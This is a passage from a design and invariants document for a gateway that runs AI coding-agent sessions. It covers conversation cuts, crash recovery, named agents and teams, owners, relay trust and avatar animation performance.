  deferred operation follows the same rule: evaluate current state at admission and on every event,
  and give every wait a bounded idle, terminal and reload outcome. Codex and provider have no `inputSnapshot`; they confirm, so they never refuse this way.
  `pnpm smoke:cut` proves the claude stamping on a real CLI, an early interrupt included.
- **The stop is quiet.** `#stop` detaches the sockets, evicts the registry watchers **before**
  `close` (so no `session_closed` webhook, push or notification for a session that is not ending),
  kills its running shells explicitly, and drops its bridge and executions. A real close (`DELETE`)
  stays loud. A new stop path for a cut keeps that order.
- **The engine store is never touched.** n's engine conversation stays where the engine wrote it;
  n+1 is a fresh engine session (no `resume`, no `forkSession`, no provider restore) under the
  target's engine home, the store state a native `/clear` leaves. So `claude --resume`, the CLI's
  stats and the desktop app keep seeing every conversation. History reads (`history-reader.ts`:
  `getSessionMessages`, codex `thread/read`) only read, erase forgets only the gateway's pointer, and
  no runner option may keep the engine from persisting (`persistSession: false` is pinned out by a
  test). Stopping a runner for sleep, a cut or retire never discards engine state.
- **The intent stays until the successor is durable.** `cut` is written `prepared` (and read back)
  before the stop and becomes `committed` with the commit. It is cleared once startup (awaited up to
  `agentStartupTimeoutMs`) succeeds and `#durability` reads back a runtime for n+1:
  - a resumable engine whose runner names its engine conversation needs that id in the runtime;
  - a resumable engine whose runner names none yet is accepted with no engine id, unless a
    first-message identity is owed (a pending prompt for n+1); an idle start has no conversation
    to name, and requiring one would fail every cut without a prompt;
  - an engine without resume needs a `live` (or `parked`) runtime; one with neither resume nor
    `persistLive` has nothing to keep and is accepted at once. Its startup is not ready until the
    runner can take a snapshot (`snapshotTakeable`): a start with a prompt runs its turn at once,
    and the provider engine's `snapshot()` is undefined while a turn runs. Checked earlier, the
    readback finds nothing and `#failStart` fences the session for good (4.6.0's silent loss).
    `#failStart` reports through `onDiagnostic` (`lifecycle`).

  **Failure before and after the commit differ.** A refusal, or a failure before the commit (rolled
  back), leaves n as it was. A start that fails after the commit (startup or readback) keeps n+1,
  the committed intent and a durable `startFailed: { n, error }`, and the door answers 502; Retry
  start (`/conversations/retry`) starts the same n, never a second cut.
- **Crash recovery runs before listen** (`cuts.recover`, after `parking.hydrate` and
  `reconcileIdentity`). `prepared` rolls back: nothing was committed, so n resumes. `committed`
  starts n+1 once, and resumes a successor that already names its engine conversation instead of
  replacing it. A `sending` prompt becomes `uncertain`. A prompt is sent only while `pending`; an
  `uncertain` one waits for a person (`/conversations/pending { send }`, Send again or Dismiss) and
  holds every cut door meanwhile, because a cut would drop its only durable copy. A create is the
  same intent from 0 to 1 (`firstStarted`), so a crashed create recovers by the same rules.
- **A closed generation never finishes a cut.** Past every await the cut re-checks that its
  generation is open and, for a settling write, that the intent is still the committed one; a hot
  reload mid-cut answers 503 `GENERATION_ENDED` and leaves the intent for the next generation.
- **Announce only after the commit.** The old socket gets `conversation_started { conversation,
  epoch }` and close 4011 (`CONVERSATION_ENDED_CLOSE_CODE`) once the commit is durable; a rolled-back
  cut closes with 1012 so a reconnect lands on n again. Clients need not read the frame: they
  reconnect to the same id and the `attached` hello names n+1 (a new epoch, so the replay resyncs).
  A typed `/clear` sent with a `clientId` is acked with its cut's outcome, never before it is known.
- **Peers address the session, not a conversation.** A peer send lands in the current
  conversation and is refused while a cut runs (`delivered: false`). Input queued in n is answered
  in n or goes down with n's refusal; it is never carried into n+1.
- **Executions end with their conversation.** A result for a call parked in n that arrives at n+1
  is refused (409), authorized against n's history entry (`endedExecution`).
- **Jobs never cut.** Every door refuses a job run (409 `JOB_CUT_REFUSAL`), and Edit settings
  refuses one too: a job run has no next conversation.
- **`activityCount` and `proseCount` are lifetime counts for the id; `numTurns` is not.** The cut
  writes the counts it read from n (the max with the record's old base) as `cut.counters` and, at
  the commit, `SessionRecord.counters`; n+1's runner gets them as `counterBase` and adds its log's
  own counts. `counterBase` is a transient config key: `runtimeStore()` hands the record's value to
  every runtime it reads, so a park, sleep, wake, restart or a runtime clear never drops it, and
  the dormant rebuild re-applies it after the host's hook. Without it a read mark of n (keyed by the
  stable id, max-merged) swallows n+1's first messages. `numTurns` stays per conversation because
  `newConversationGate` reads 0 as an empty conversation.
- **A cut announces only after it lifts its gate.** `#startCommitted` reaches `#announce` (the
  `conversation_started` frame, and the `executed` ack of a typed `/clear`) a few awaits before
  `#cut`'s `finally` ungates, so a client acting on either at once met `CUT_IN_PROGRESS`. Inside the
  gate an announcement is held in `#announcing` and sent after the ungate; recovery and retry-start
  run ungated and announce at once. The same gap made tests race: `settled()` in
  `test/helpers.ts` waits for `record.cut` to clear and for the gate to lift.

## Named sessions (the identity index, retire, history)

A named session ("agent") is a session record plus an identity row in the agent index
(`agents.json` in the CLI) under the same id. Naming changes nothing about conversations: every
session, named or not, cuts the same way (§ Conversation cut).

- **Field authority.** The record owns `conversation`, `owner`/`scope`, `requested` (what the next
  conversation starts from), `running`, `runtime` and the history. The index owns name, avatar,
  brief, sharing, lead, order, remote team state and roster. `PATCH /agents/:id` takes the
  lifecycle lock, validates the whole patch (`previewUpdate` plus the settings' create ladder)
  before any write, writes the record (`requested`, `owner` and the runtime's copy) first, then the
  index. Engine settings are always merged from the record's `requested`, never from the index,
  which keeps only a cache for the synchronous readers (owner stamping, the permission-mode check
  of a team across owners); `syncSettingsCache` reconciles settings and owner from the record
  before every update, after an index write that refused or threw, and at startup. An owner
  transfer rewrites `owner` in the record, `requested`, `running`, the runtime's info and config,
  parking's remembered config and the live runner, so a wake, a cut or a restart keep it. `AgentInfo.config`
  reads set and cleared engine settings from `requested`, so it shows the profile the create pinned.
- **Create named: record, index row, start.** `POST /agents` and `POST /sessions { agent }` open
  the record (read back), write the index row in `createRunner`'s `beforeStart`, then start the
  engine, so a team member never runs a turn unnamed. Every non-job create opens its record with
  a first-start intent (the cut's committed intent from 0 to 1, target = `requested`) and its
  first message as `pendingPrompt` `pending`, in the same write; the prompt becomes `sending`
  before the engine's start. The intent stays until the first conversation is durable (the cut's
  startup and readback rules, settled in the background; a later cut waits for it), so a crash
  anywhere is recovered by `cuts.recover` under the same id: a fresh start with a `pending`
  prompt, never a resend of a `sending` one (it surfaces as `ConversationsResponse.pendingPrompt`
  with state `uncertain`).
  A failed start is Retry start. A named create's intent also carries its identity (the index row
  it is about to write, avatar recipe and brief included, held only until the start is durable),
  and its first start never runs without the row: recovery writes a missing row from that copy
  under the same validation, under a free variant of the name (`Atlas 2`) when another agent took
  it since. A join to another gateway that did not finish leaves `startFailed` with the reason and
  no engine started; delete it and create it again. A cut behind a first start waits at most `agentStartupTimeoutMs`,
  then answers 409. While
  the intent is owed a record with no runner lists as `starting`. A failed index write closes the
  runner and discards the record. Shutdown leaves in-flight intents for the next generation.
- **A name is given at create and kept.** `PATCH /sessions/:id { agent }` only edits an agent's
  identity (operator only): an unnamed session is a 409 and `{ agent: null }` a 400. There is no
  adopt: `POST /agents` refuses every field outside `CreateAgentRequest` with 400
  (`unsupported field: adopt`), never creating a different session. `runTeamMove` refuses an
  unnamed mover before any change.
- **Retire: hold, tombstone, then close.** `DELETE /agents/:id { expectedGeneration }` and `DELETE
  /sessions/:id` on a named session take the lifecycle locks of the agent and every member (sorted,
  one acquisition), re-check that the team did not change and the conversation is the one named,
  then hold every leaving session (a counted gate plus the parking fence: no work, no wake) before
  the tombstones (and the released members) land as one index `apply`. Each record then closes on
  its own (`closeLocked` with `holdOnFailure`); one that fails stays held and hidden (404, off the
  list, no peer reach) while the others finish, the DELETE answers 500, and a second `DELETE
  /agents/:id` on the tombstone or the startup pass finishes it. The DELETE route takes these
  locks itself instead of the per-route one, because the locks are not reentrant.
- **`DELETE /agents/:id` names its conversation.** It requires `expectedGeneration` (400 without)
  and re-checks it with the caller's sight of the session inside the lock, as the
  `/sessions/:id/conversations` routes do. New conversation, Retry start and Send again or Dismiss
  live only on `/sessions/:id/conversations`.
- **Startup reconciliation** (`reconcileIdentity`, before `cuts.recover`): a tombstone whose record
  is still open finishes its close; an index row with no record is dropped with a diagnostic. The
  drop runs only with a durable `sessions.store`: on the memory default every row would look orphaned.
- **The index store must apply atomically.** `AgentStore` is `{ list, apply }`, one
  transition's rows in one write, so a retire with released members can never land half.
- **Runtime absent is not a status.** `GET /sessions` lists from the records: a runner or runtime
  says what a session is; a record with neither (it ran and left nothing to wake) is listed
  `failed` and refuses a wake, unless its first start is still owed (`starting`); closed records
  only with `?closed=1`. A `failed` record with a `running` config can still be cut: New
  conversation is its way back. The lost conversation joins the history from the record alone,
  with no engine id and `transcript: 'unavailable'` (`ConversationCuts.#cut`, `orphanEntry`).
- **History comes from the engine's own store; the gateway keeps no transcript.** A history entry
  carries engine identity, recorded profile home, cwd and frozen auth; `services/history-reader.ts`
  reads it (claude `getSessionMessages`, codex an isolated `thread/read` app-server) without ever
  building a runner. A provider entry keeps its snapshot. The home is pinned at create
  (`config.engineHome`), so an entry reads the store it was written to.
- **Past conversations are read-only on every path.** `GET /sessions/:id/conversations[/n]` and the
  WS `?conversation=n` replay bypass `resolveSession` and authorize on the entry's frozen `auth`
  (owner and scope as they were at the cut), so a later scope or owner change neither leaks old
  history nor locks out its readers. A history socket accepts no command and never falls through
  to the current runner, and its info is never decorated from the live session (no current name,
  team, shells or owner). Erase (`DELETE .../conversations/:n`, operator) forgets the gateway's
  pointer, keeps n, times, executions and `auth`, and reads as `unavailable`; the current
  conversation is refused (409) and n is never reused.
- **Closing an unnamed session keeps its history.** `DELETE /sessions/:id` appends the current
  conversation and sets `closedAt` (`closeLocked`); the record lists only under `?closed=1` and its
  past conversations stay readable. A job run is the same unnamed session and never cuts.
- **Tombstones are not agents.** Outside lookup, teams, relay publishing and name reservation;
  `GET /agents?retired=1` lists them with history rows read from their closed records.

## Agents and teams (`/agents`, `SessionInfo.agent`)

An agent is a named session: its identity row (`AgentService`, `services/agents.ts`, persisted by
an `AgentStore`) shares the session's id, and the session record owns everything else (§ Named
sessions). `docs/ARCHITECTURE.md` § Agents and teams has the shape.

- **The store is the source of truth; `SessionInfo.agent` is decoration.** `AgentService.decorate`
  rides `ProjectInfoService`'s `decorate` chain, so every `withProject` funnel (list, get, WS hello,
  notifications, peers) carries it, and parked or dormant records never embed it.
- **Deleting an agent keeps its history.** `DELETE /agents/:id` (and `DELETE /sessions/:id` on a
  named session) retires it: tombstone first, then the record's close, members released.
  § Named sessions.
- **The library default is an in-memory store**, so a host that forgets `agentStore` loses every
  agent on restart or hot reload while their sessions survive as plain cards. The CLI shipped that
  bug once: `stateDirDefaults` built `<state-dir>/agents.json` and `startInstance` never passed it
  on. Anything `stateDirDefaults` builds needs a test through `startInstance`, not only through
  `createWorkerServer`.
- **`#` mentions match the agent name first** (`resolvePeerMentions`, `peerSessionOption`), then
  the title and id. A new agent's session has no title, so a title-only lookup offers it by short id.
- **The brief never rides the wire.** It is an agent field that becomes `instructions` (host
  authority, §Host instructions) inside `buildRunner`, looked up by session id, so a dormant wake or
  a parked rebuild re-derives it. A create passes it explicitly (`createRunner(config, { brief })`)
  because the index row is written only after the runner is built.
- **`/agents` is operator-only** (route auth `operator`, the same 404 as a missing route): the brief
  is model-visible text.
- **Every agent write is one serial transition** (`AgentService`: `create`, `patch`,
  `update`, `retire`, `drop`, `reserveJoin`). Validation, reservation and the write run together against
  the record as it is at write time, so two concurrent moves cannot form a cycle and a write
  prepared before an await (a reconcile answer) patches only its own fields and never restores an
  old lead. Nothing awaits another gateway inside one: ask first, then patch. `create` is the only whole-record write; `patch` on a retired id
  is a 404, so a late patch never revives an agent, and `create` refuses a retired or duplicate
  id. `retire` writes the lead and its released members as one store `apply`. `close()` (from `releaseDirectories`) refuses every later
  transition and resolves once the write in flight has landed; server close awaits it, and hot
  reload awaits close before the next generation hydrates, so an old generation cannot write over
  the new one's store. `TeamLinks.reconcile` never rejects (timer and relay welcome launch it
  unhandled) and a pass stops at its next step once `stop()` runs.
- **A remote join is a reservation, not a lock, and it has an op.** `reserveJoin` runs
  `leadRefusal`, mints the join's `op` and marks the agent joining before the `team.join` frame;
  for an existing agent it also writes `pendingJoin` to the store in the same transition (a draft
  has no record: a crashed create leaves no agent, and the lead's half dissolves). While it stands,
  the agent cannot change lead, be anyone's local lead, be invited or accept a join, and
  `inboundStatus` answers `known` for that op even as an unsaved draft. The commit
  (`create(draft, joined)` or `update(.., { joined })`) requires the reservation with the same op;
  retiring the agent drops it, so the commit is refused and `TeamLinks` sends `team.leave` to
  withdraw the lead's acceptance. A `pendingJoin` read back at hydrate is a restored reservation:
  reconcile asks the lead for its op and commits on `known`, drops it on `known: false`, and waits
  on silence. PATCH `lead: null` cancels any join (in flight or restored) and sends `team.leave`
  for its op; a late acceptance then finds no reservation and is withdrawn. Status answers echo the
  asked op and are matched on it, since a binding and a rejoin can name the same pair.
- **Every edge carries the op of the join that made it** (`remoteLead.op` on the member,
  `remoteMembers[].op` on the lead), and `team.leave`, `team.release` and every `team.status` edge
  carry it too. Each side acts only on its own current op, so a late leave never removes a later
  membership, and the lead's question about an op the member no longer holds is answered
  `known: false`. The op is the member's consent: the member's gateway decides its own `lead`, and
  nothing read from a lead (rosters included) ever sets it. A join frame without an op is refused.
- **Teams are one level deep, enforced in one place.** `leadRefusal` refuses a lead joining a team,
  anything joining a member, and self-leading, as 409s whose `error` is drawn as the drop tooltip,
  so the strings are UI copy. A team is only "some agent has `lead` = me"; there is no team record.
- **The peers rule is `teamReaches(from.agent, to.agent)` after the scope rule**, a pure function in
  `protocol`. A member is published to the relay only when its team spans gateways
  (`AgentService.spansGateways`) **and** the connection negotiated `teams` (a link with teams off
  would list it to everyone), and only then does a member reach the relay (`reacher` in `peer-relay.ts`).
  Every remote team claim is checked against this gateway's records first
  (`AgentService.vouches`): the agent id must name the gateway the origin or row came from, and a
  claim to be a member of a lead **here** needs that lead's accepted `remoteMembers` entry, and a
  claim to a lead on a third gateway needs that lead's roster, cached by `TeamLinks` because an
  agent here is bound to the same lead, listing the claimant and confirmed within `rosterFreshMs`
  (60 s). Without a fresh roster teammates are denied while the member stays restricted. The gateway applies this to inbound peeks and sends (`teamAdmits`, then
  `teamReaches` over the origin and the qualified target, so a remote member cannot reach an
  outsider here either), to every remote row, and to peek answers. A peek answer travels through
  the relay unqualified, so both ends qualify it with the answering gateway (`qualifyEntry`,
  `relayPeek` in `services/peers.ts`). Refusals read as "no such session", the scope rule's posture.
- **A peer message is captioned with the sender's agent name**, not its session title, both locally
  and across the relay (the relay's `originOf` uses `agent.name ?? title`). Remote rows carry
  `agent`, `role`, `team` and `owner`; a remote member's `team` is resolved from the visible lead row
  or, when the lead is local, from this gateway's own agents.
- **A cross-gateway edge has two halves, each written only by its own gateway** (`TeamLinks`,
  `services/team-links.ts`). The member's gateway holds `lead` as a qualified `gateway:agentId`
  plus a `remoteLead` cache; the lead's gateway holds an `accepted` entry in `remoteMembers`, which
  it publishes as the registry entry's `accepts` so the relay can validate the member's claim.
  `lead` stays set on the member whatever happens, so every `lead !== undefined` check fails closed.
  A qualified lead is only ever written with the relay's `team.join` answer in hand
  (`AgentService.update(id, patch, { joined })`); the rest of a PATCH lands first, so a bad name never
  strands a join the lead accepted.
- **Only an authoritative answer dissolves an edge.** The 15 s reconcile (and one on every relay
  `welcome`) sends `team.status` per other gateway; `known: false` from that gateway removes the
  edge, while offline, a timeout or an edge the rules drop from the answer only marks it
  (`remoteLead.state: 'unreachable'`, `unreachableSince` on the lead side). An agent mid-join counts
  as holding its edge (the reservation above), so a lead-side reconcile racing the member's write
  is not answered "unknown".
  Leave, release and retire send a frame best-effort and never wait for the other side.
- **The lead's gateway issues its roster; member gateways only cache it, in memory.** Members are
  derived (local members plus accepted remote entries), never stored; `roster: { epoch, rev,
  digest }` on the lead is bumped and persisted before a changed list is sent. Rosters ride
  `team.status` both ways (the lead's request, its answer to a member gateway), and any write that
  changes a spanning lead's list schedules a reconcile within `soonMs`. A member gateway takes only
  rosters for leads of the gateway that sent them and bound to an agent here, refuses a lower
  revision, takes an equal or higher one or a new epoch, and never an epoch it replaced. It reports
  what it holds as `seen`; a lead behind a member's revision (a restored store) starts a new epoch.
- **Agent records carry `schema` (2).** Every hydrate normalizes them deterministically and writes
  the changes in one `apply`: halves from before ops get `legacyOp(lead, member)` and state
  `unconfirmed` (restricted, and while its lead's `accepts` and roster leave it out, no gateway or
  relay vouches for its claim, so it reaches nobody) until the first status
  exchange where the other side holds the same op confirms them, or `known: false` dissolves them.
  A conflicting migrated edge (a member that also leads, a lead that is also a member) is neither
  asked about, answered for nor confirmed, through one `#eligible` test, so it stays unconfirmed
  until the lead dissolves it and sends `team.release`. Before `hydrate` a gateway gives no status
  answer (rows without `known`) and refuses team frames: an empty store must never answer "unknown",
  which would dissolve every edge the other side holds. A record with a higher schema is loaded and never written,
  reconciled or published, not even as a plain session (`PeerAgentTeams.withheld`). Rollback:
  3.6.1 reads a remote `lead` as a member of a missing local lead (restricted).
- **Acceptance is an invitation or `relay.teams.acceptFrom`, by agent owner.** `POST
  /agents/:id/remote-members { agent, owner? }` records a 10 min `invited` entry with the owner the
  invitee must join under (the lead's own when omitted); a join is accepted only when the origin's
  owner (the relay's, see § Relay) matches it. A stored edge holds only for the owner it was agreed
  with, and a join or status answer that names no owner is refused (the joiner sends `team.leave`):
  absence is never a wildcard. `acceptFrom` waives the invitation only when the
  joining agent's owner is the lead agent's. An accepted member that rejoins under another owner
  than the one stored on its entry needs a new invitation. `relay.teams` is part of the relay
  link's identity, so a hot reload with edited policy dials fresh instead of adopting the old
  connection.
- **Owners are per session and per agent, stamped once** (R3 workstream F,
  `_docs/plans/R3-F-OWNERS.md`). A session's `SessionInfo.owner` is the runner config's durable
  `owner` (agent's owner > profile `owner` > server option `owner` / CLI `--owner` > the relay's one
  enrolled owner), echoed by `baseInfo`; an agent's `owner` is resolved at create or naming and
  persisted, and an agent still without one is stamped from its profile at hydrate and at each
  welcome once an owner is known, never re-resolved. A gateway is multi-owner when its profiles and default, the owners
  its records still carry (seeded at hydrate, added as sessions resolve and as snapshots go out),
  and every owner the relay ever enrolled it with in this process come to more than one: counting
  config alone forgets a session kept from before a profile edit. There a session or agent that
  resolves to no owner is refused (409), and
  `peerReaches` matches a missing owner with nobody. Profile and enrollment edits never move an
  existing agent; `PATCH /agents/:id { owner }` does, and only outside teams (no lead, members,
  invitations or pending join).
- **Agent names are unique per gateway, ignoring case** (`AgentService.nameRefusal`, 409 on
  create, naming and rename, re-checked inside the create transition). Names address agents in `#`
  mentions and `peers_send`, so a twin would be unreachable by name. Naming without a name takes
  the session title through `freeName` ("Title 2") instead of refusing.
- **A relay-defaulted owner is read, never stamped.** A gateway enrolled without an owner gets the
  relay's placeholder (`operator`) with `defaulted: true` on `welcome`/`owners`. `OwnerService`
  keeps it out of the enrolled set and out of `multi()`: `stampOwner`/`forProfile` (create, naming,
  `stampOwners`, session-factory) answer only explicit owners and may leave a record unstamped;
  `defaultOwner`/`ownerFor` (`decorate`, meta, peers, team links) fall back to the placeholder while
  nothing else names an owner. So on the wire nothing changes, and the first explicit enrollment
  stamps every unstamped agent once (`stampOwners` on `online` and on `ownersChanged`). This is the
  laptop incident of 2026-10-08: 10 agents persisted `owner: operator` and could no longer team
  with MAGWIN's `tobias`.
- **Renaming an owner is `POST /owners/rename { from, to }`** (operator; CLI `workerdeck owners
  rename`). A rename, not a transfer: whole teams move together, live sessions get
  `Runner.setOwner` plus parking's live config, and stored records are rewritten in place. `to`
  must be `known`. Refused (409, nothing written) while an agent of `from` holds an edge to another
  gateway (`remoteLead`, `remoteMembers`, `pendingJoin`, a join in flight, or frozen): the other
  side stored `from` for it. The retained owner set is rebuilt afterwards so a renamed-away owner
  stops making the gateway look multi. A profile still naming `from` keeps stamping new sessions
  with it; that is configuration, edit it. Never hand-edit `agents.json` under a running gateway.
  Parking's rename rewrites live sessions' stored records too (else a restart restores `from`),
  after draining queued writes (a first save in flight is not listed yet), and no wake overlaps it: it awaits wakes in flight, and a wake asked for meanwhile waits on
  `#renaming`, because a runner factory still building from the old record would register `from`
  after the rewrite (`parking-rename.test.ts`).
- **One peer rule, local and remote: `peerOps`** (`protocol/agents.ts`; `peerReaches` is its
  `list`), answered per operation (list, send, peek). The team rule, and sessions of different
  owners reach each other only through a team (lead and member, or teammates), or as two
  **shared** top-level agents: a card (no paths, profile, context or checklist) and messages,
  never a peek. Both sides must be shared; members and plain sessions never are. Nothing of
  another owner is sent to a session in `bypassPermissions` or `dontAsk`, team or not, and such a
  session is never published as shared. The relay's `teamAllows` + `accessOps` mirror it with
  team claims checked against the lead's accepts; the target gateway re-checks every inbound
  frame against the current record, and checks a send once more on the woken runner right before
  `sendMessage` (a wake is asynchronous), so lowering sharing blocks the next frame. A target that
  names no owner takes this gateway's one owner (`OwnerService.defaultOwner`, which counts profile
  owners and the relay's enrolled owners too), never the sender's. A team across owners refuses, at
  join on both gateways, an agent whose effective mode (live session, config, profile default) is
  `bypassPermissions` or `dontAsk`; a later switch is caught at delivery. `PATCH
  /agents/:id { sharing }` republishes at once. `AgentInfo.sharing` is stored at create (the
  request, else profile `defaults.sharing`, else `agentSharing.default` / `--agent-sharing`, else
  private), absent
  reads as private, and a gateway with `agentSharing.allowShared: false` (`--agent-sharing never`)
  publishes no agent as shared without rewriting records (R3 workstream G,
  `_docs/plans/R3-G-SHARING.md`). Private never cuts a team: lending a member works whatever
  either side's sharing says. A local join to a lead of another owner needs
  `crossOwner: true` on the request (create, naming, PATCH); `crossOwnerDrop` in `ui` tells a
  client when to ask. Owners separate agents, not people: everyone holding a shared gateway's key
  is a co-administrator of every owner on it.
- **Clients join leads across gateways through each gateway's `GatewayMeta.relay`.** `groupRows` takes
  `relayHosts` (relay gateway name to client host id, `relayHostsOf`), and a member whose
  `AgentRef.leadGateway` names an unconfigured gateway draws top-level. A drop across gateways is two
  operator calls in `runTeamMove` (`@workerdeck/client`, shared by web and VS Code): invite on the
  lead's gateway, then PATCH the qualified lead on the mover's; `teamDropRefusal` refuses it without
  both relay identities online with `teams`, or between two agents of different owners (their
  `SessionInfo.owner`, falling back to the host's relay owner for an older gateway).
  VS Code reads the relay identity on the same `/meta` poll as locality (`relayOfCached`).
- **No team-change notice.** Telling a member it joined would be a message, and a message starts a
  paid turn on an idle session; members learn their team from `peers_list` (`agent`, `role`, `team`). `agent` (the agent's name)
  is what a model addresses by: a session's title is its topic, so `smoke:teams` failed on titles alone.
- **Sleep defaults on for agents.** `EngineSleepTimers` takes `afterMsFor` (the agent's
  `sleepAfterMs`, else the gateway's `agentSleepAfterMs`, else 15 min) over the gateway's `afterMs`,
  and so watches every sleepable runner even when the gateway default is 0. `0` at either level means
  never, as for `engineSleepAfterMs`, and an agent's own value (`0` included) beats the gateway's.
  For an agent's session the agent ladder replaces `engineSleepAfterMs` outright: a gateway with
  plain sessions on 5 min and agents on `never` leaves agents awake. CLI `--agent-sleep-after`
  (`never` maps to 0), VS Code `workerdeck.host.agentSleepAfterMinutes` (default 15, passed only
  when it differs, as `never` for 0).
- **An avatar is a face: a recipe, never an image.** `AgentInfo.face` / `AgentRef.face`
  (`AgentFace`, `packages/protocol/src/faces.ts`) names a kind and a colour for a fixed set of
  slots (backdrop, tile, antenna, visor, eyes, mouth); clients draw it from one part builder in
  `packages/ui/src/lib/face-svg.ts`: `faceHtml` for anything animated, `faceSvg` for files. The gateway draws nothing and serves no image route; it rolls,
  validates (`agentFaceError`, size capped at `AGENT_FACE_MAX_BYTES`) and stores. Unknown kinds draw
  as their slot's first kind, so an older client survives a newer kit.
- **Colours are swatches, never hex.** A colour is `<swatch>[/<tone>]`; `project` stands for the
  session's project swatch (`projectSwatch(info.project?.root ?? info.cwd)`, the `PROJECT_ACCENTS`
  order), so a face follows its project and an absent colour means the project. Tones are per-theme
  OKLCH custom properties (`--sw-<swatch>-<tone>` in `theme.css`), which `faceThemeDeclarations`
  must agree with: VS Code's tab icons are written with the literal values.
- **A roll is deterministic per seed and project** (`rollFace(seed, projectSwatch)`): a new agent
  rolls from its id, `POST /agents/:id/avatar { seed? }` rerolls (random without one) and stores the
  seed, `{ face }` replaces the face whole. `change_avatar` takes the same seed, or per-part
  `{ kind?, color? }` args merged over the current face (`mergeAgentFace`). The tool is stamped only
  on an agent's session (`BuildOptions.agent` on create, `agents.get(id)` on every rebuild), so a
  session named by PATCH gets it at its next wake, not at once.
- **The face carries the status, not a badge.** `faceStateOf` maps the row (a folded lead passes its
  team's state) to idle, asleep, starting, working, attention, failed or closed; CSS keyframes on
  `.wd-face.st-<state>` animate transform and opacity only, offset per agent by `--d` from the id
  hash, and stop under `prefers-reduced-motion`.
- **An animated face is HTML layers, never one SVG.** Chromium (VS Code's Electron included) never
  composites a transform animation inside SVG at a device scale above 1: on Retina every moving
  part restyled, painted and committed the page 60 times a second (13 cards cost a webview renderer
  about 40% CPU). `faceHtml` lifts each transform-animated part into its own `span` over static SVG
  art; opacity animations stay in SVG, which composites. Sizes scale the geometry through `--k`
  (`calc(var(--k, 1) * Npx)` in the keyframes, origins and offsets), never `zoom` (zoom is what
  blocks compositing) nor a `transform` on the root (a render pass per face per frame). Verify with
  a CDP trace: steady state is about 0 `ProxyMain::BeginMainFrame` and no `DrawRenderPass` per frame.
  The same rule binds every icon: never put `animate-spin` (or any transform animation) on an `<svg>`,
  even the root of a lucide icon; spin a wrapping `span` (`Spinner` does). The markup is set as `innerHTML` and React only
  rewrites it when the string changes, so a poll that changes nothing never restarts an animation.
- **Looping UI motion runs at about 12 fps, on one shared clock.** Even a fully composited
  animation makes the GPU process draw a frame on every vsync, 120 per second on a ProMotion Mac: one
  moving face cost about 10% GPU, a visible list about 60% in VS Code. `motion-clock.ts` owns it: a
  component that can show a loop calls `useMotionClock(active)`, which sets `data-motion-clock` on
  the root while anyone is joined; `theme.css` then pauses every looping class (`.wd-face *`,
  `.term-shimmer`, `.animate-spin`, `.animate-pulse`, the scrubber marks) and one interval advances
  those paused `CSSAnimation`s by the elapsed time (14 cards: GPU 32% to 10%). The cost is the frame
  rate, not the number of moving parts. A new looping animation joins the clock: add its class to
  both the CSS rule and `CLOCKED_ANIMATIONS`, and call the hook where it renders; one-shot enter and
  exit animations stay on the compositor. `term-shimmer` matters most: `background-position` never
  composites, so free-running it repaints the transcript every vsync. `[data-face-paused]` and
  `.wd-face[data-paused]` stay frozen.
  Every agent row, team members included, fills the backdrop to context use: amber from `CONTEXT_CAUTION` (30%), coral from `CONTEXT_CRITICAL` (50%), one `contextWarning` rule in TS and Rust.

## Relay (cross-gateway peers)

`docs/ARCHITECTURE.md` §Across gateways has the shape. These are the invariants.

- **The gateway is authoritative; the relay only caches.** The relay never edits a gateway's
  rows. It replaces them on `registry.snapshot`, applies `registry.delta` only when `seq` is
  exactly one more than the last, and otherwise sends `registry.resync`. A digest mismatch at the
  same `seq` resyncs too; a digest at a different `seq` is in flight and ignored. A dropped socket
  clears that gateway's rows at once, so there is no stale window to reason about.
- **Deletes are found by diffing, never by events.** The publisher compares `host.snapshot()` with
  what it last sent, every tick. Do not add "notify the relay on delete" hooks as the mechanism;
  `nudge()` exists for latency only. The digest hashes each entry's canonical JSON (sorted keys,
  `undefined` dropped), which is why both sides must go through `canonicalJson`: a field order
  difference would otherwise resync forever.
- **The sender half of every routed request comes from the connection.** `origin.gateway` is the
  authenticated socket's name, and `origin.sessionId`, `name` and `engine` come from **the relay's
  copy of that gateway's registry**, so a `from` the gateway never published is refused (an empty
  list, "no such session"). A session outside the ceiling can therefore neither be reached nor
  reach out.
- **The ceiling is enforced twice, the rules once.** The gateway announces `expose.allow` in
  `hello` and the relay intersects every rule with it, but the gateway re-checks the op on every
  inbound frame and re-checks `expose.scope` on the target (`relayPeek` / `relaySend` resolve
  through `exposedInfo`). A misconfigured or compromised relay cannot widen either.
- **Owner is per entry, checked against the enrolled set** (`ownerOf` in `relay.ts`). Enrollment
  holds one `owner` or, with `--owners`, a set; a gateway that negotiated the `owners` feature
  names each entry's and each team frame's owner (a draft has no entry, so `team.*` frames and
  every `team.status` edge carry it), and the relay keeps a named owner only when it is enrolled
  and matches the agent's published entry. A gateway enrolled with one owner speaks for it on
  every entry. An entry or frame whose owner resolves to nothing is dropped, so removing an owner
  from the set takes its rows off every list and route at the next reload. `opsBetween`'s
  `crossOperator`, list projection, origins, the invite budget and `TeamResult.owner` (the lead's,
  stamped by the relay) all use the two endpoints' owners, never the sockets'.
- **One enrollment shape, one wire version.** Every `gateways.json` entry is `{hash, enrolledAt,
  owners?}` (no `owners` = the relay's default owner); an entry in the layout from before 4.0.0
  (`owner`, `ownersHash`) refuses the relay's start. Relay wire version 2 has owners built in, so
  a 3.x gateway or relay is refused at hello (`versionMismatch`), never served with one owner
  standing in for several. A join retry or a `team.status` question under the edge's op still holds only for the owner
  the edge was accepted with (an edge stored without one fits any). A known `team.status` answer
  carries the answering agent's owner, stamped by the relay like `TeamResult.owner` (a claim the
  target may not make falls back to its published entry, never through), so a join recovered
  after a restart stores `remoteLead.owner` too and is refused for an unprompted mover across owners.
- **An owner change reaches a connected gateway** (`relay owner` / `relay owners`, then reload) as
  an `owners` frame (`owner`, `owners`, `defaulted`); the gateway calls `host.ownersChanged`,
  restamps and republishes, without a reconnect.
- **Link drops log their cause.** The relay-client's "connection lost" line carries the close
  code, "after no traffic from the relay" when the heartbeat (2 x `heartbeatMs` + 1 s) terminated
  it, the link's uptime and a timestamp: an event-loop stall on either side looks like a 1006.
  Caddy closes proxied websockets on every config reload unless the route sets
  `stream_close_delay`.
- **The relay is trusted; the gateway checks stop other gateways, not the relay** (R3.7
  decision 1). The relay carries roster, owner and origin assertions faithfully, and every
  gateway-side check (`vouches`, rosters, accepts, owner fits) catches a claim *another gateway*
  makes that the relay forwards. Nothing is signed end to end, so a compromised relay can forge
  any origin, owner or roster and is not contained. Run it on a trusted tailnet or behind TLS, and
